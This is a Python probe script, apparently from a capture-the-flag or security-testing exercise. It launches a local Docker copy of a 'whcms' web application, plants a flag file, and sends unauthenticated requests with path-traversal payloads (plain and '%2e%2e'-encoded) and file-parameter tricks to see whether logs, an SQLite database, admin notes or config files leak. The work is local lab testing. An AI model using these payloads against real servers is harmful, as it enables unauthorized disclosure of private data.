#!/usr/bin/env python3
from __future__ import annotations

import importlib.util
import json
import os
import subprocess
import time
import urllib.request
from pathlib import Path


ATTEMPT = Path(__file__).resolve().parent
OUT = ATTEMPT / "world_readable_artifact_http_probe"
HELPER_PATH = ATTEMPT / "unauth_route_corpus_probe.py"
LOCAL_FLAG = "NHNC{WORLD_READABLE_HTTP_PROBE}"


def load_helper():
    spec = importlib.util.spec_from_file_location("route_helper", HELPER_PATH)
    if spec is None or spec.loader is None:
        raise RuntimeError("cannot load route helper")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    mod.OUT = OUT
    mod.RUNTIME = OUT / "runtime"
    mod.NAME = f"whcms-codex09-worldread-{os.getpid()}"
    return mod


def start_stack_with_cache(h, port: int) -> subprocess.Popen:
    cache = OUT / "pkg-cache"
    cache.mkdir(parents=True, exist_ok=True)
    script = f"""
set -euo pipefail
printf '%s\\n' '{LOCAL_FLAG}' >/flag.txt
chown root:root /flag.txt
chmod 0400 /flag.txt
export APP_ROOT=/app
export DATA_DIR=/app/data
export CONFIG_DIR=/app/config
export LOG_DIR=/app/logs
export UPLOAD_DIR=/app/uploads
export DB_PATH=/app/data/whcms.sqlite
export PUBLIC_KEY_PATH=/app/config/uov_public.bin
export PRIVATE_KEY_PATH=/run/whcms/uov_private.json
export SIGNER_SECRET_PATH=/run/whcms/signer_secret
export SIGNER_URL=http://127.0.0.1:9100
export HTTP_PORT=3000
export SIGNER_PORT=9100
export WS_SOCKET_PATH=/run/whcms/whws.sock
export PKG_NATIVE_CACHE_PATH=/work/{h.rel(cache)}
mkdir -p /app/data /app/config /app/logs /app/uploads /run/whcms "$PKG_NATIVE_CACHE_PATH"
chown -R whcms:whcms /app/data /app/config /app/logs /app/uploads /run/whcms "$PKG_NATIVE_CACHE_PATH"
gosu whcms /app/bin/whcms-signer >/work/{h.rel(OUT / 'signer.stdout')} 2>/work/{h.rel(OUT / 'signer.stderr')} &
gosu whcms /app/bin/whws >/work/{h.rel(OUT / 'whws.stdout')} 2>/work/{h.rel(OUT / 'whws.stderr')} &
gosu whcms /app/bin/whcms-web >/work/{h.rel(OUT / 'web.stdout')} 2>/work/{h.rel(OUT / 'web.stderr')} &
wait
"""
    cmd = [
        "docker",
        "run",
        "--rm",
        "--name",
        h.NAME,
        "-p",
        f"127.0.0.1:{port}:3000",
        "-v",
        f"{h.CHAL}:/work",
        "-v",
        f"{h.RUNTIME / 'data'}:/app/data",
        "-v",
        f"{h.RUNTIME / 'config'}:/app/config",
        "-v",
        f"{h.RUNTIME / 'logs'}:/app/logs",
        "-v",
        f"{h.RUNTIME / 'uploads'}:/app/uploads",
        "-v",
        f"{h.RUNTIME / 'run'}:/run/whcms",
        "--platform",
        "linux/amd64",
        "--entrypoint",
        "/bin/bash",
        h.IMAGE,
        "-lc",
        script,
    ]
    return subprocess.Popen(
        cmd,
        stdout=(OUT / "docker.stdout").open("wb"),
        stderr=(OUT / "docker.stderr").open("wb"),
        env=h.docker_env(),
    )


def main() -> int:
    h = load_helper()
    OUT.mkdir(parents=True, exist_ok=True)
    h.prepare()
    port = h.free_port()
    proc = start_stack_with_cache(h, port)
    rows = []
    try:
        h.wait_ready(proc, port)
        opener = urllib.request.build_opener(h.NoRedirect)
        paths = [
            "/logs/uov-selftest.log",
            "/logs/requests.log",
            "/data/admin-note.txt",
            "/data/whcms.sqlite",
            "/config/uov_meta.json",
            "/config/uov_public.bin",
            "/app/logs/uov-selftest.log",
            "/app/data/admin-note.txt",
            "/app/data/whcms.sqlite",
            "/app/config/uov_meta.json",
            "/assets/../logs/uov-selftest.log",
            "/assets/%2e%2e/logs/uov-selftest.log",
            "/assets/../../logs/uov-selftest.log",
            "/assets/../data/admin-note.txt",
            "/assets/%2e%2e/data/admin-note.txt",
            "/assets/../../data/admin-note.txt",
            "/assets/../config/uov_meta.json",
            "/assets/%2e%2e/config/uov_meta.json",
            "/assets/../../config/uov_meta.json",
            "/public/assets/../../logs/uov-selftest.log",
            "/static/../logs/uov-selftest.log",
            "/files/../logs/uov-selftest.log",
            "/download?file=/app/logs/uov-selftest.log",
            "/public-key?path=/app/logs/uov-selftest.log",
        ]
        for path in paths:
            res = h.request(opener, f"http://127.0.0.1:{port}{path}")
            sample = res.get("body_sample", "")
            expected_public_key = path.startswith("/public-key") and res.get("status") == 200 and sample.startswith("WHUOV10")
            reflected_404 = res.get("status") == 404 and path in sample
            artifact_leak = (
                res.get("status") == 200
                and not expected_public_key
                and any(
                    marker in sample
                    for marker in [
                        '"event":"selftest"',
                        '"sig_hex"',
                        "The whale account",
                        "SQLite format 3",
                        "uov_meta",
                    ]
                )
            )
            rows.append(
                {
                    "path": path,
                    "status": res.get("status"),
                    "body_len": res.get("body_len"),
                    "interesting": any(
                        marker in sample
                        for marker in [
                            "selftest",
                            "sig_hex",
                            "The whale account",
                            "WHUOV10",
                            "sqlite",
                            LOCAL_FLAG,
                        ]
                    ),
                    "expected_public_key": expected_public_key,
                    "reflected_404": reflected_404,
                    "artifact_leak": artifact_leak,
                    "body_sample": sample[:240],
                }
            )
    finally:
        h.run(["docker", "rm", "-f", h.NAME], timeout=20)
        try:
            proc.terminate()
        except Exception:
            pass

    interesting = [row for row in rows if row["interesting"]]
    artifact_leaks = [row for row in rows if row["artifact_leak"]]
    summary = {
        "port": port,
        "tested_count": len(rows),
        "interesting_count": len(interesting),
        "interesting_rows": interesting,
        "artifact_leak_count": len(artifact_leaks),
        "artifact_leak_rows": artifact_leaks,
        "status_counts": {str(code): sum(1 for row in rows if row["status"] == code) for code in sorted({row["status"] for row in rows}, key=str)},
        "conclusion": (
            "No world-readable runtime artifact was exposed over unauthenticated HTTP if artifact_leak_count is 0. "
            "Reflected 404 path text and the expected fixed /public-key response are classified separately."
        ),
    }
    (OUT / "report.json").write_text(json.dumps({"rows": rows, "summary": summary}, indent=2) + "\n")
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    print(json.dumps(summary, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
